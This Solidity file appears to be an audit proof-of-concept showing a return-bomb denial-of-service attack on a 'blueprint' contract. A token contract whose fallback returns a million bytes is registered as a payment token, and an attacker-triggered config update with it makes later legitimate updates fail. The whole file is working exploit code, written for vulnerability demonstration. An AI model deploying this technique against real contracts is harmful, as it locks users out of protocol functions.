// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L04_r1 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L04_r1 is ExhibitHarness {
    ReturnBombToken_9110_L04_r1 bomb;
    address attacker = address(0xA11CE);
    uint256 nonce;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(attacker);
        _attacker(attacker);
        _protocol(address(blueprint));

        bomb = new ReturnBombToken_9110_L04_r1();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(bomb));
        blueprint.setCreateAgentTokenCost(address(bomb), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(bomb), 100e18);

        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 p1, bytes32 r1) = _setupRequest();
        (bytes32 p2, bytes32 r2) = _setupRequest();

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), p1, r1, "config1"
        );
        vm.prank(attacker);
        (bool okBefore,) = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "before failed");

        vm.prank(attacker);
        (bool okAttack,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(bomb), p2, r2, "config2"
            )
        );
        assertFalse(okAttack, "attack did not revert");

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), p2, r2, "config3"
        );
        vm.prank(attacker);
        (bool okAfter,) = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "no DoS: fresh update succeeded");
    }

    function _setupRequest() private returns (bytes32 projectId, bytes32 requestID) {
        nonce++;
        projectId = keccak256(abi.encodePacked(block.timestamp, attacker, nonce));
        vm.prank(attacker);
        requestID = blueprint.createAgentWithToken(projectId, "proposal", address(0), "url", address(mockToken));
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }
}
